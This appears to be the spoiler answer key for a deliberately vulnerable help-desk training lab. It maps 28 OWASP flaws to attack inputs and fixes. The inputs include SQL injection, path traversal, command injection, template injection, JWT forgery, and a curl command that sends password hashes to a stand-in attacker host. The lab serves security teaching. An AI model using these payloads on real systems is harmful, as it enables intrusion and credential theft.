# Vulnerability map (spoilers)

Intentionally vulnerable. Run on localhost only. The app enforces a normal role model (user / agent / admin); the flaws below are the gaps in it.

Accounts: admin/admin123, agent/agent123, dave/agent456, alice/password1, bob/password2, carol/welcome1.
Reset codes are "emailed" to the server's stdout (`[mailer] ...`). Reset data: `./itsm-lab --reset`.

| # | OWASP | Where | How to find it | Fix |
|---|-------|-------|----------------|-----|
| 1 | A03 SQLi (auth bypass) | `POST /auth/login` username | `admin'--` (errors are generic, so confirm by behaviour/timing) | parameterise |
| 2 | A03/A01 SQLi, in-band (UNION) | `GET /tickets?q=` and `status=` | `q=x%') OR 1=1--` returns other users' tickets; `UNION SELECT` (9 columns) dumps other tables, e.g. users' hashes/api keys, straight into the ticket list | parameterise |
| 3 | A01 IDOR on comments | `POST /tickets/{id}/comments` has no scope check | comment on another user's ticket | reuse `canAccess` |
| 4 | A01 IDOR on attachments | `/attachments/{id}/download`, `/view`, upload to `/tickets/{id}/attachments` | iterate sequential ids | scope check |
| 5 | A01 IDOR on users | `GET /users/{id}` returns any user incl. `api_key` | change id | self/admin only |
| 6 | A01 Mass assignment (ticket) | `PUT /tickets/{id}` applies status/assignee/requester from the body for requesters | add `"status":"resolved","assignee_id":N` | allow-list by role |
| 7 | A01 Privilege escalation (profile) | `PUT /users/{id}` applies `role` from the body (self-edit allowed) | add `"role":"admin"`, re-login | ignore role unless admin |
| 8 | A01 Forced browsing | `/admin/export` and `/debug/config` need only a login; UI links are admin-only | request directly as a user | role check |
| 9 | A01 Forced browsing (unlinked) | `/debug/pprof/` unauthenticated | browse it | remove / protect |
| 10 | A07 JWT flaws | HS256 secret `secret`, `alg:none` accepted, `exp` ignored, role read from the token | forge `role:admin` | strong key, fixed alg, validate exp, re-read role |
| 11 | A04/A07 Weak password reset | 4-digit code, time-seeded, never expires, no attempt limit | brute force `/auth/reset-password` | long random single-use token, expiry, throttling |
| 12 | A02 Weak password storage | unsalted MD5 | crack hashes obtained via #1/#2/export | argon2/bcrypt |
| 13 | A03 Stored XSS | ticket description and comments rendered as HTML; only `<script>` tags are stripped | `<img src=x onerror=...>` | encode / real sanitiser |
| 14 | A03 Stored XSS via attachments | `/attachments/{id}/view` serves by file extension, same origin | upload `.html` / `.svg` | download-only, `nosniff`, separate origin |
| 15 | A04 Unrestricted upload | extension blacklist is case-sensitive | upload `shell.PHP` | allow-list, random names |
| 16 | A01 Path traversal (write) | upload uses the raw multipart filename | filename `../x` | `filepath.Base` |
| 17 | A01 Path traversal (read), filter bypass | `GET /files?name=` (undocumented, login required) | a single-pass strip of `../` is applied, so plain `../` fails; use `....//....//etc/passwd` | confine path |
| 18 | A10 SSRF | `POST /tickets/{id}/attachments/from-url` | `http://127.0.0.1:5432`, metadata IPs | allow-list, block internal ranges |
| 19 | A03 OS command injection | `POST /admin/ping` (admin) | `127.0.0.1; id` | no shell, validate host |
| 20 | A03 SSTI | `GET /admin/report?template=` (admin): unknown names parsed as Go templates | `{{.Config.JWTSecret}}`, `{{.Query "select ..."}}` | never parse user input |
| 21 | A03 Blind SQLi, out-of-band only | `POST /admin/import` YAML values concatenated into INSERTs. Import runs in a background goroutine and always returns 202: no errors, output or timing reach the caller | inject via a field, e.g. `x'); COPY (SELECT string_agg(password_md5,',') FROM users) TO PROGRAM 'curl http://attacker/?d=...'--` or `dblink_connect` (DB role is superuser). Needs a listener you control | parameterise; least-privilege DB role |
| 22 | A08 Untrusted data | the import trusts the document, including roles | import `role: admin` | validate / sign |
| 23 | A01 CSRF | session cookie accepted, no SameSite, JSON content-type not enforced | `text/plain` form POST | SameSite, tokens |
| 24 | A05 Misconfiguration | CORS reflects any Origin with credentials; no security headers | check headers | restrict origins |
| 25 | A04 Race condition | `POST /tickets/{id}/claim` check-then-act | parallel requests | conditional UPDATE |
| 26 | A09 Logging failures | login request bodies (passwords) logged; failed logins not logged | read stdout | log events, not secrets |
| 27 | A10 Open redirect | `GET /redirect?url=` (unlinked) | | allow-list |
| 28 | A05 Verbose errors | raw DB/JWT error text returned: `GET /users/abc` (pgx error), `listUsers`, and `invalid token: ...` (distinguishes malformed vs bad signature, a signing oracle for #10) | send malformed ids / tokens and read the `error` field | generic messages, log details server-side |

Where a class appears more than once, each entry is a different variation: SQLi is auth bypass (#1), in-band UNION (#2) and blind out-of-band (#21); path traversal is write (#16) vs read with a filter bypass (#17); IDOR is write (#3), file (#4) and record read (#5); XSS is DOM/HTML injection with a weak filter (#13) vs file-served (#14); forced browsing is login-only (#8) vs unauthenticated (#9).

Not implemented: A06 (vulnerable components, no old pinned dependencies yet), XXE (Go's `encoding/xml` doesn't resolve entities), and rate limiting is absent everywhere.
